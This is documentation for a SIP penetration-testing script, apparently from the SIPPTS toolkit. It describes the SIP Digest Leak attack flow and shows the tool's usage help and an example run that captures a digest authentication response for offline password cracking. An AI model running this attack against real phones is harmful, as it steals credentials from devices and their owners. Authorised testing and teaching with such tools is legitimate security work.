SipDigestLeak exploits the vulnerability discovered by Sandro Gauci that affects a large number of hardware and software devices. The description of the vulnerability is here: https://resources.enablesecurity.com/resources/sipdigestleak-tut.pdf

The goal is to make a call to a telephone device (by a INVITE message). When in the other side someone answer the call, there will be no audio and then he or she will hang up. Then we will receive a BYE message. Next we will send a 407 proxy authentication required. If the telephone device is vulnerable, it will response with another BYE message that will include an authentication response.

Having the response we can try to obtain the password by a bruteforce attack on our local machine.

```
Script                                                         Phone
      ---> INVITE                                          ---> 
      <--- 100 Trying                                      <---
      <--- 180 Ringing                                     <---
      <--- 200 OK                                          <---
      ---> ACK                                             --->
      <--- BYE                                             <---
      ---> 407 Proxy Authentication Required (with digest) ---> 
      <--- BYE (with digest response)                      <---
```

# Usage #
```
$ python3 sipdigestleak.py -h

usage: sipdigestleak.py [-h] [-i IPADDR] [-r RPORT] [-p PROTO] [-d DOMAIN] [-cd CONTACT_DOMAIN] [-fn FROM_NAME] [-fu FROM_USER] [-fd FROM_DOMAIN] [-tn TO_NAME] [-tu TO_USER]
                        [-td TO_DOMAIN] [-ua USER_AGENT] [-o OFILE] [--local-ip LOCALIP] [--user USER] [--pass PWD] [--auth AUTH] [--sdp] [--sdes] [-v] [-f FILE] [-l LFILE]
                        [-ping]

☎️  SIPPTS BY 🅿 🅴 🅿 🅴 🅻 🆄 🆇

█████████████████████████████████▀█████████████████████████████████████████████
█─▄▄▄▄█▄─▄█▄─▄▄─███▄─▄▄▀█▄─▄█─▄▄▄▄█▄─▄▄─█─▄▄▄▄█─▄─▄─███▄─▄███▄─▄▄─██▀▄─██▄─█─▄█
█▄▄▄▄─██─███─▄▄▄████─██─██─██─██▄─██─▄█▀█▄▄▄▄─███─██████─██▀██─▄█▀██─▀─███─▄▀██
▀▄▄▄▄▄▀▄▄▄▀▄▄▄▀▀▀▀▀▄▄▄▄▀▀▄▄▄▀▄▄▄▄▄▀▄▄▄▄▄▀▄▄▄▄▄▀▀▄▄▄▀▀▀▀▄▄▄▄▄▀▄▄▄▄▄▀▄▄▀▄▄▀▄▄▀▄▄▀

💾 https://github.com/Pepelux/sippts
🐦 https://twitter.com/pepeluxx

 -= Exploit the SIP Digest Leak vulnerability =-

options:
  -h, --help                                      show this help message and exit
  -i IPADDR, --ip IPADDR                          Host/IP address/network (ex: mysipserver.com | 192.168.0.10 | 192.168.0.0/24)
  -r RPORT, --remote_port RPORT                   Remote port (default: 5060)
  -p PROTO, --proto PROTO                         Protocol: udp|tcp (default: udp)
  -d DOMAIN, --domain DOMAIN                      SIP Domain or IP address. Ex: my.sipserver.com (default: target IP address)
  -cd CONTACT_DOMAIN, --contact_domain CONTACT_DOMAIN
                                                  Domain or IP address for Contact header. Ex: 10.0.1.2
  -fn FROM_NAME, --from_name FROM_NAME            From Name. Ex: Bob
  -fu FROM_USER, --from_user FROM_USER            From User (default: 100)
  -fd FROM_DOMAIN, --from_domain FROM_DOMAIN      From Domain. Ex: 10.0.0.1
  -tn TO_NAME, --to_name TO_NAME                  To Name. Ex: Alice
  -tu TO_USER, --to_user TO_USER                  To User (default: 100)
  -td TO_DOMAIN, --to_domain TO_DOMAIN            To Domain. Ex: 10.0.0.1
  -ua USER_AGENT, --user_agent USER_AGENT         User-Agent header (default: pplsip)
  -o OFILE, --output_file OFILE                   Save digest to file in SipCrack format
  --local-ip LOCALIP                              Set local IP address (by default try to get it)
  --user USER                                     Authentication user
  --pass PWD                                      Authentication password
  --auth AUTH                                     Authentication mode [www|proxy] (default: www)
  --sdp                                           Send SDP in INVITE messages
  --sdes                                          Send SDES in SDP
  -v, --verbose                                   Increase verbosity
  -f FILE, --file FILE                            File with several IPs (format: ip:port/proto ... one per line)
  -l LFILE, --log_file LFILE                      Save result into a file
  -ping                                           Ping host before send attack


The SIP Digest Leak is a vulnerability that affects a large number of SIP Phones, including both hardware
and software IP Phones as well as phone adapters (VoIP to analogue). The vulnerability allows leakage of
the Digest authentication response, which is computed from the password. An offline password attack is then
possible and can recover most passwords based on the challenge response.
```

# Example #
```
$ python3 sipdigestleak.py -i 192.168.2.235

[!] Target: 192.168.2.235:5060/UDP
[!] Caller: 100
[!] Callee: 100

[=>] Request INVITE
[<=] Response 100 Trying
[<=] Response 180 Ringing
[<=] Response 200 OK
[=>] Request ACK
	... waiting for BYE ...
[<=] Received BYE
[=>] Request 407 Proxy Authentication Required
[<=] Received BYE with digest
[=>] Request 200 Ok

Auth=Digest username="pepelux", realm="asterisk", nonce="lcwnqoz0", uri="sip:100@192.168.2.235:56583;transport=UDP", response="31fece0d4ff6fd524c1d4c9482e99bb2", algorithm=MD5
```